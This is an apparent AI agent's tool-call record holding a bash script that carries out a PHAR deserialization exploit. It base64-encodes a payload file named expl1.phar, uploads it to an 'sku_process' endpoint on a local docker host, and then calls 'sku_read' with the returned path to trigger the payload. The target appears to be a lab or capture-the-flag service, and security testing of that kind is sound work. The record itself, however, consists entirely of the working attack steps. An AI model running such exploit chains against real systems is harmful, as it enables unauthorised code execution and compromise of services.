# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"set -o pipefail\nB64=$(docker exec skumodel base64 -w0 /tmp/expl1.phar)\nRESP=$(curl -s --noproxy '*' --max-time 8 --data-urlencode \"data=$B64\" http://172.18.0.2:4455/sku_process)\necho \"upload: $RESP\"\nFP=$(printf '%s' \"$RESP\" | python3 -c 'import sys,json;print(json.load(sys.stdin)[\"file_path\"])')\necho \"file_path=$FP\"\necho '=== trigger phar ==='\ncurl -s --noproxy '*' --max-time 8 --data-urlencode \"file_path=$FP\" http://172.18.0.2:4455/sku_read\necho","timeout":45},"identifier":"phar_chain_json_parse_fix"}
```

